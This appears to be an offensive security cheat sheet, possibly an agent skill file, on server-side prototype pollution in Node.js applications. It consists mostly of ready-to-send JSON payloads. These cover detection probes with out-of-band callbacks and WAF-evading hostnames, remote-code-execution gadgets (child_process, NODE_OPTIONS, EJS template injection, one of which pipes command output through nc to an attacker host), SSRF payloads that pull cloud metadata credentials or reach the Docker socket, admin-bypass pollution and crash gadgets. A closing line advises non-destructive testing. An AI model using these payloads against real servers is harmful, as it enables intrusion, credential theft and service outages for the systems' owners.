# Server-Side Prototype Pollution (SSPP) — detection & RCE/SSRF/authz gadgets

SSPP pollutes `Object.prototype` in a **Node.js process**, where it is sticky for
the process lifetime and shared across all requests. The win is the gadget chain:
Node's standard library and popular npm packages contain *universal gadgets* that
turn a single polluted property into **RCE, SSRF, authz bypass, or DoS**. The hard
part is detection — real property pollution usually *breaks* the app, so you lean on
non-destructive differential oracles. Legend: `‹…›` · `▸` · `⚑` · `★`.

Foundation: [PortSwigger SSPP](https://portswigger.net/web-security/prototype-pollution/server-side)
and the [Silent Spring paper (USENIX Security 2023)](https://www.usenix.org/conference/usenixsecurity23/presentation/shcherbakov).

---

## Where the pollution source is

- **JSON request bodies** merged/assigned into config/model objects (`Object.assign`
  deep, lodash `merge`/`defaultsDeep`/`set`, custom `for..in` merges, ORM upserts).
- **Query / form bodies** parsed by `qs`/`express`/`body-parser` with `allowDots`
  or `[]` nesting.
- **Config / uploaded files** parsed into objects (YAML/INI/CSV/`.npmrc`) — the NPM
  CLI RCE used a crafted package config.
- **Second-order**: a value stored in a DB/cache then merged on a later request.

Primary vector (bread-and-butter):
```json
{"__proto__":{"‹CANARY›":"polluted"}}
```
Filter-bypass vector:
```json
{"constructor":{"prototype":{"‹CANARY›":"polluted"}}}
```

⚑ `JSON.parse` creates an *own* `__proto__` property (inert). SSPP fires only when
the app then **merges/copies/path-sets** that key into another object. Target
`POST`/`PUT`/`PATCH` endpoints that update a profile/settings/config object.

---

## Detection (blind, non-destructive oracles)

Prefer these over polluting a "real" property (which crashes things). Reset state
after each (many persist until process restart).

**▸ Polluted-property reflection ★.** An endpoint that echoes the updated object
serializes inherited props (`for..in`/`JSON.stringify` of a spread). Inject and grep:
```json
{"user":"wiener","firstName":"Peter","__proto__":{"json_canary":"REFLECTED"}}
```
Response contains `"json_canary":"REFLECTED"` ⇒ confirmed.

**▸ Express `json spaces` ★.** Changes JSON response indentation with no reflection.
```json
{"__proto__":{"json spaces":10}}
```
Resend any JSON request; compare indentation in Burp **Raw**. Reset with
`{"__proto__":{"json spaces":0}}` (or restart). Fixed in Express >4.17.3.

**▸ Status-code override (`http-errors`).** Force an error endpoint to an obscure
status.
```json
{"__proto__":{"status":510}}
```
Then trigger a handled error; a `510` (vs default `400`/`500`) confirms it. Choose a
rare code so it can't occur naturally.

**▸ Charset / UTF-7 (`body-parser`) ★.** Force the parser to decode bodies as UTF-7.
```json
{"__proto__":{"content-type":"application/json; charset=utf-7"}}
```
Send a reflected value as UTF-7 (`+AGYAbwBv-` = `foo`); if it comes back as `foo`,
the prototype `content-type` won. ⚑ `_http_incoming._addHeaderLine` drops a real
header when the inherited property is set, so this even overrides the client's own
`Content-Type`.

**▸ `qs` options** — `parameterLimit`, `ignoreQueryPrefix`, `allowDots`:
```json
{"__proto__":{"parameterLimit":1}}        // send 2 query params → only 1 parsed
{"__proto__":{"ignoreQueryPrefix":true}}  // ?? foo=bar now parses foo=bar
{"__proto__":{"allowDots":true}}          // ?foo.bar=baz now nests
```

**▸ CORS `exposedHeaders`.** Watch `Access-Control-Expose-Headers` appear:
```json
{"__proto__":{"exposedHeaders":["x-canary"]}}
```

**▸ OAST `NODE_OPTIONS` spawn probe ★★.** The decisive proof a *command* sink is
reachable — a DNS/HTTP callback when a child process later spawns.
```json
{"__proto__":{"argv0":"node","shell":"node","NODE_OPTIONS":"--inspect=‹ID›.oast.site\"\".oastify\"\".com"}}
```
⚑ The `""` inside the host defeats WAF hostname scrapers; strip them if the target
is clean. A callback ⇒ you have a path to RCE (below).

**Don't use for detection** (DoS-prone): overriding `expect`, `body`, encoding, or
core function props — they can hang/crash the process.

Automate source discovery with the **Server-Side Prototype Pollution Scanner** Burp
extension (BApp Store) — map with Burp's browser, select in-scope history, right-click
→ Extensions → SSPP → pick a technique or Full scan (`08`).

---

## RCE gadgets (Node.js core — Silent Spring universal gadgets)

Pollute, then send the request whose handler reaches the sink. The polluted property
is read from an *options object the app left partially unset* (`spawn(cmd,args)` with
no `opts`, `require(pkg)`, etc.).

### child_process (the main road to RCE)

**▸ `spawn` / `spawnSync` / `execSync` — `shell` + `env.NODE_OPTIONS` ★★.**
```json
{"__proto__":{"shell":"node","env":{"NODE_OPTIONS":"--require /proc/self/environ"}}}
```
- `shell` replaces the executed command with a shell of your choice.
- `env.NODE_OPTIONS` is inherited by the spawned child; `--require ‹file›` runs a
  module at startup, `--inspect-brk=0.0.0.0:‹port›` opens a debugger (reverse shell).
- `--require /proc/self/environ` + putting JS in another env var (or a controllable
  file) is the classic self-contained trick.

**▸ `execSync` — `shell` + `input` (no env) ★.** For when `env` is locked down.
```json
{"__proto__":{"shell":"vim","input":":! id > /tmp/pp\n"}}
```
⚑ `shell` = bare executable (no args), run with `-c`, must read stdin. `vim`/`ex`
qualify; Node itself can't (treats `-c` as syntax-check). For non-stdin tools, pivot
via `curl -d @-` or `xargs`.

**▸ `fork` — `execArgv` = `--eval`.**
```json
{"__proto__":{"execArgv":["--eval=require('child_process').execSync('id')"]}}
```

**▸ `spawn`/`execFile` — `argv0`.** Combine with `NODE_OPTIONS` when `shell` alone
is constrained:
```json
{"__proto__":{"argv0":"node","shell":"node","NODE_OPTIONS":"--inspect=‹ID›.oast.site"}}
```

### require / import

**▸ `require` — `main` (G4/G5).** `require('pkg')` with no declared `main` in the
package's `package.json` falls back to a polluted `main` path → loads attacker code
(needs a known file on disk; chain with upload/LFI). Fixed in Node v18.19.0.
```json
{"__proto__":{"main":"/var/www/uploads/‹shell›.js"}}
```

**▸ `import` — `source` (ACE).** Dynamic `import()` with a polluted `source` → code.

### env-var side-channel (works even without shell control)

**▸ `env.GIT_SSH_COMMAND` ★.** When the app later spawns `git`, this runs instead of
ssh — the Silent Spring **NPM CLI** RCE.
```json
{"__proto__":{"env":{"GIT_SSH_COMMAND":"‹command›"}}}
```
Other high-value env vars copied to children: `NODE_OPTIONS`, `LD_PRELOAD`,
`BASH_ENV`, `PATH`.

---

## RCE gadgets (template engines & npm packages)

Template compilers read options from the prototype; many are RCE sinks (the
"Universe of Prototype-pollution-gadget-Finding" / Silent Spring npm corpus).

- **EJS `outputFunctionName`** (CVE-2022-29078, <3.1.7) — injected into compiled
  code; the cleanest template RCE:
  ```json
  {"__proto__":{"outputFunctionName":"x);process.mainModule.require('child_process').execSync('id');//"}}
  ```
- **EJS `client` + `escapeFunction`**:
  ```json
  {"__proto__":{"client":1,"escapeFunction":"JSON.stringify;process.mainModule.require('child_process').exec('id|nc ‹YOUR-HOST› 4444')"}}
  ```
- **Pug `block`**, **Handlebars `type`/`body` (4.5.2)**, **`lodash.template` `sourceURL`**,
  **`doT` `global`**, **jade/squirrelly/ect/mote/ractive** — all ACE gadgets; pollute
  the engine's compile option, then render (see `05`).
- **npm ACI packages** (spawn wrappers): `cross-spawn`, `coffee`, `ping`,
  `play-sound`, `python-shell`, `nodemailer` (`sendmail`/`path`/`args`),
  `forever-monitor` (`command`), `download-git-repo`/`git-clone` (`GIT_SSH_COMMAND`),
  `workerpool`/`liftoff`/`requireg` (`env.NODE_OPTIONS`), `growl` (`exec`), `gm`
  (`appPath`) — each reaches a command via a polluted option (`05`).
- **Kibana Timelion** (CVE-2019-7609) — historical `.es().props(label.__proto__.env.*)`
  → `NODE_OPTIONS=--require /proc/self/environ` RCE.

---

## SSRF gadgets

**▸ `http`/`https` request options.** Pollute what the dev left unset to redirect
an outbound call (cloud metadata, internal host):
```json
{"__proto__":{"hostname":"169.254.169.254","path":"/latest/meta-data/iam/security-credentials/","port":80,"method":"GET"}}
```
**▸ TLS downgrade.** `{"__proto__":{"NODE_TLS_REJECT_UNAUTHORIZED":0}}` — accept any
cert so an internal-TLS SSRF succeeds.
**▸ `fetch` `socketPath`.** `Object.prototype.socketPath='/var/run/docker.sock'` →
SSRF to a local unix socket (Docker API → RCE). `fetch` also has a `body` gadget to
inject a request body.
**▸ `tls.connect` `path`/`port`.** Second-order SSRF.

Cross-reference the `ssrf` skill (when built) for exploiting the resulting request.

---

## Authorization / logic pollution (easiest safe impact)

Access checks that read a property off an object that never sets it are bypassable:
```json
{"__proto__":{"isAdmin":true}}
{"__proto__":{"role":"admin"}}
{"__proto__":{"authenticated":true}}
{"__proto__":{"canEdit":true,"isActive":true}}
```
⚑ Pollution does **not** override an object's own prop — so this only works where the
non-privileged object lacks its own `isAdmin`/`role`. Many `if (user.isAdmin)` checks
do exactly that for normal users. Low-noise, high-value, and easy to demo safely.

---

## DoS gadgets (note potential, don't run on prod)

- `http.Server.listen` `backlog` = non-integer → segfault.
- Override `toString`/`then`/`hasOwnProperty`/`Symbol.iterator` → crashes in deep
  code paths.
- Force every response to a bad `status`/`statusCode`.
- Body/encoding overwrite → request hangs.

---

## Library / framework CVEs worth fingerprinting

| CVE | Library | Operation / gadget |
|---|---|---|
| CVE-2019-11358 | jQuery <3.4.0 | `$.extend(true,…)` deep merge pollution |
| CVE-2018-16487 | lodash <4.17.11 | `merge`/`mergeWith` pollution |
| CVE-2019-10744 | lodash <4.17.12 | `defaultsDeep` constructor-payload pollution (CVSS 9.1) |
| CVE-2020-8203 | lodash <4.17.20 | `zipObjectDeep`/`set` path pollution |
| CVE-2020-7598 | minimist <0.2.1/<1.2.3 | arg parser `--__proto__.x` pollution |
| CVE-2022-29078 | ejs <3.1.7 | `outputFunctionName` SSTI (pollution-gated RCE, CVSS 9.8) |
| CVE-2019-7609 | Kibana Timelion | `__proto__.env.NODE_OPTIONS` → RCE |
| CVE-2023-26136 | tough-cookie <4.1.3 | `CookieJar` rejectPublicSuffixes prototype pollution |
| CVE-2021-20083/4/5/6/7/8/9 | jQuery plugins / purl / MooTools | client-side query-parser pollution |

> Keep SSPP PoCs non-destructive: prefer authz/flag or reflection oracles, prove RCE
> with `id` or a DNS ping to **your own** collaborator (not a shell on a shared box),
> and tell the client the process must be restarted to clear a sticky pollution.
